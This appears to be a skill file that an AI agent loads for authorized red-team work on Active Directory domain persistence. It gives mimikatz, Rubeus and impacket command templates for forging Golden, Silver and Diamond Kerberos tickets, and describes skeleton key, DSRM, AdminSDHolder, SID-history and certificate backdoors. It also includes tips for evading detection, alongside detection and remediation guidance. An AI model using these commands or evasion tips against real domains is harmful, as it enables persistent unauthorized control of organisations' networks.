---
name: godmode-ad-persistence
description: "Active Directory domain persistence for authorized red-team operations: forged Kerberos tickets (Golden, Silver, Diamond, Sapphire), krbtgt abuse, DCSync-backed credential persistence, DSRM logon, AdminSDHolder/SDProp backdoors, GPO and scheduled-task footholds, certificate-based persistence (ADCS), skeleton key, and SID-history injection. Load when, during a sanctioned engagement, you have Domain Admin / DC access and need to establish or analyze durable domain persistence, or to understand how each technique is detected and removed."
version: "1.0.0"
last_verified: "2026-12-25"
category: active-directory
surface: "Active Directory domain persistence"
severity: critical
difficulty: advanced
triggers:
  - "golden ticket"
  - "silver ticket"
  - "diamond ticket"
  - "krbtgt"
  - "adminsdholder backdoor"
  - "dsrm persistence"
  - "sid history injection"
  - "ad domain persistence"
tags:
  - active-directory
  - persistence
  - kerberos
  - credential-access
mitre:
  - T1558.001
  - T1558.002
  - T1207
  - T1098
  - T1484.001
  - T1136.002
cwe:
  - CWE-284
capec:
  - CAPEC-560
tools:
  - mimikatz
  - rubeus
  - impacket
  - certipy
  - bloodhound
prerequisites:
  - godmode-rules-of-engagement
  - godmode-dcsync-dcshadow
related:
  - godmode-kerberoasting
  - godmode-delegation-abuse
  - godmode-adcs-abuse
  - godmode-ad-acl-abuse
authorization: required
sources:
  - title: "The Hacker Recipes — Persistence (Active Directory)"
    url: "https://www.thehacker.recipes/ad/persistence"
    kind: research
  - title: "MITRE ATT&CK — T1558 Steal or Forge Kerberos Tickets"
    url: "https://attack.mitre.org/techniques/T1558/"
    kind: standard
  - title: "Microsoft — Kerberos Golden/Silver ticket & krbtgt guidance"
    url: "https://learn.microsoft.com/en-us/defender-for-identity/"
    kind: docs
  - title: "SpecterOps — An ACE Up the Sleeve / AdminSDHolder & AD DACL persistence"
    url: "https://specterops.io/blog/"
    kind: research
  - title: "Rubeus & mimikatz documentation"
    url: "https://github.com/GhostPack/Rubeus"
    kind: tool
---

# Active Directory Domain Persistence

Once an engagement reaches Domain Admin / DC compromise, persistence proves "if we were a real adversary, how long could we keep this and how hard is it to evict?" This skill catalogs durable domain footholds and — equally important for the report — how each is detected and remediated. Several of these require the `krbtgt` hash or replication rights (see `godmode-dcsync-dcshadow`).

> **Authorization:** These are post-DA, high-impact persistence techniques. Only deploy with explicit written approval; log every artifact you create (ticket lifetimes, SIDs, GPO/ACL changes, certificates) so the blue team can fully remove them at engagement end. Clean up what you plant. See `godmode-rules-of-engagement`.

## Quick Workflow

1. Confirm you have the material each technique needs (krbtgt hash, DCSync rights, a service account hash, DA on a DC, CA control).
2. Pick the **least-detectable, most-removable** technique that meets the objective.
3. Record every artifact (ticket contents, injected SIDs, ACEs, GPO links, certs) in your cleanup log.
4. Demonstrate re-entry once; don't scatter multiple backdoors.
5. Tear down at the end; hand the blue team the detection + removal notes below.

---

## Forged Kerberos Tickets

### Golden Ticket (forged TGT via krbtgt)

Needs the domain `krbtgt` NT/AES key (from DCSync/NTDS) + domain SID. Forges a TGT for any user/groups.

```text
# mimikatz (prefer AES key over RC4 for OPSEC)
kerberos::golden /user:fakeadmin /domain:corp.local /sid:S-1-5-21-... /aes256:<krbtgt_aes256> /ptt
# Rubeus
Rubeus.exe golden /aes256:<krbtgt> /user:fakeadmin /domain:corp.local /sid:S-1-5-21-... /ptt
# impacket (offline .ccache)
ticketer.py -aesKey <krbtgt_aes256> -domain-sid S-1-5-21-... -domain corp.local fakeadmin
```

Use realistic lifetimes (default 10h/7d) — the classic 10-year golden ticket is a detection signature. Prefer an existing privileged username over a non-existent one.

### Silver Ticket (forged TGS for one service)

Needs a **service account** hash (or machine account hash). Forges a service ticket directly — no DC contact, so very quiet, but scoped to that service/host.

```text
kerberos::golden /user:admin /domain:corp.local /sid:S-1-5-21-... /target:host.corp.local /service:cifs /rc4:<machine_or_svc_hash> /ptt
```

### Diamond & Sapphire Tickets (modern, stealthier)

- **Diamond:** request a *real* TGT, then decrypt/modify its PAC (groups) with the krbtgt key and re-encrypt — so it inherits legitimate ticket fields instead of mimikatz defaults.
  ```text
  Rubeus.exe diamond /krbkey:<krbtgt_aes> /user:lowpriv /password:<pw> /enctype:aes /ticketuser:admin /domain:corp.local /dc:dc01
  ```
- **Sapphire:** like Diamond but sources the PAC from a privileged account via S4U2self+U2U, yielding a fully legitimate-looking privileged PAC (impacket `ticketer.py -request -impersonate`).

Diamond/Sapphire exist specifically to evade the heuristics that catch golden tickets — but they still fail once krbtgt is rotated twice.

## Credential-Store Persistence

- **DCSync on demand:** if you hold replication rights (or an ACL that grants them), you can re-pull any hash anytime instead of planting a ticket — see `godmode-dcsync-dcshadow`.
- **DSRM:** the Directory Services Restore Mode local admin on a DC can be configured for network logon (`DsrmAdminLogonBehavior=2`), giving a persistent local-to-DC backdoor.
- **Skeleton Key** (`misc::skeleton`): patches LSASS on a DC so a master password works for any account. In-memory only, very invasive, trivially killed by reboot — note it, rarely use it.

## ACL / Object Persistence (survives password resets)

- **AdminSDHolder / SDProp:** add an ACE granting your principal rights on the AdminSDHolder object; SDProp re-stamps it onto all protected (Tier-0) groups every ~60 min — so even if removed from Domain Admins, you can re-add yourself.
- **DACL backdoors:** `GenericAll`/`WriteDACL` on key objects, `DCSync` rights (Get-Changes/Get-Changes-All) on the domain head, or `WriteOwner` on privileged groups. Map and plant via `godmode-ad-acl-abuse`; these hide well in ACLs.
- **SID History injection:** add a privileged (or cross-domain Enterprise Admin) SID to a controlled account's `sIDHistory`, granting that access invisibly to group membership.

## Certificate-Based Persistence (ADCS)

If you control a CA or can enrol as a privileged principal, a stolen/forged certificate authenticates via PKINIT for the cert's full validity (often years) and survives password changes. See `godmode-adcs-abuse` (Certipy `forge`/`ca` / golden-certificate). Rotating krbtgt does **not** revoke these — they must be revoked at the CA.

## GPO / Task / Logon Persistence

- Malicious **GPO** linked to an OU/domain (startup script, scheduled task, Restricted Groups adding your account to local admins) — high-impact, well-logged.
- Scheduled tasks / services on Tier-0 hosts; logon scripts. Lower-tier, use where appropriate.

## Current Techniques & Recent CVEs

| Date | Technique | Notes / Source |
|---|---|---|
| ongoing | **Diamond/Sapphire tickets** over Golden | evade golden-ticket heuristics by basing the PAC on a real ticket (Rubeus/impacket) |
| ongoing | **Golden certificate** (ADCS) | cert persistence survives krbtgt rotation; revoke at CA (Certipy) |
| ongoing | **AdminSDHolder** ACE | re-grants Tier-0 rights via SDProp even after group removal (SpecterOps) |
| ongoing | PAC hardening (post Nov-2021 / CVE-2021-42287/42278 era) | validates forged-ticket assumptions; keep DCs patched — verify specifics vs. advisory |

## Proving Impact (Safe PoC)

- Forge one ticket with a realistic lifetime, demonstrate authenticated access once, and log it — don't leave multiple persistence mechanisms live.
- For ACL/SID-history, show the ACE/attribute is set and that it grants access, then record it for removal.

## Detection / Defender View

- **Forged tickets:** TGS requests with no preceding AS/TGT (**4769** without **4768**), anomalous ticket lifetimes, RC4 where AES is standard, unknown/privileged usernames, encryption-type downgrades; Defender for Identity golden/silver/diamond alerts.
- **krbtgt / DCSync:** replication (**4662** DS-Replication-Get-Changes GUIDs) from non-DCs; krbtgt use patterns.
- **ACL/SID:** **5136** (directory object modified) on AdminSDHolder and Tier-0 groups; `sIDHistory` populated on normal accounts; BloodHound reveals the resulting paths.
- **Skeleton Key / DSRM:** LSASS tampering, `DsrmAdminLogonBehavior` registry change, DC logons by the DSRM account over the network.
- **Certs:** certificate logons (**4768** with certificate info) for accounts that normally use passwords.

## Remediation

- **Rotate krbtgt twice** (with the right interval) to invalidate all golden/diamond tickets; have an incident playbook for it.
- Audit AdminSDHolder and Tier-0 ACLs; alert on **5136** changes; clear illegitimate `sIDHistory`.
- Protected Users group + AES-only + enforce Kerberos FAST/armoring; disable RC4 where possible.
- ADCS: revoke rogue certs, lock down CA roles/templates, monitor enrollment (see `godmode-adcs-abuse`).
- Tier-0 isolation, LAPS, and no DA logons to lower tiers; patch DCs (sAMAccountName/PAC fixes).

## Engagement Cheatsheet

```text
# (post-DA, authorized, logged)
Rubeus.exe diamond /krbkey:<krbtgt_aes> /user:low /password:pw /ticketuser:admin /domain:corp.local /dc:dc01
# re-pull secrets anytime (if replication rights) -> godmode-dcsync-dcshadow
# ACL path for resilient re-entry -> godmode-ad-acl-abuse (AdminSDHolder)
# cert persistence -> godmode-adcs-abuse (golden certificate)
# LOG every artifact; tear down at end
```

## Pitfalls & OPSEC

- Default mimikatz golden tickets (10-year life, RC4, fake user) are a known signature — use realistic lifetimes, AES, and real usernames, or use Diamond/Sapphire.
- Don't stack many backdoors — it's noisy and hard to clean; one well-chosen, documented mechanism proves the point.
- Certificate and ACL persistence survive password/krbtgt resets — flag that prominently so remediation is complete.
- Skeleton Key and GPO backdoors are invasive/loud; prefer quieter options unless the objective requires them.

## Key References

- ATT&CK T1558.001/.002, T1207, T1098, T1484.001, T1136.002.
- The Hacker Recipes — Persistence — https://www.thehacker.recipes/ad/persistence
- SpecterOps — AD DACL / AdminSDHolder research — https://specterops.io/blog/
- Rubeus — https://github.com/GhostPack/Rubeus ; mimikatz — https://github.com/gentilkiwi/mimikatz
- Microsoft Defender for Identity — Kerberos ticket guidance — https://learn.microsoft.com/en-us/defender-for-identity/
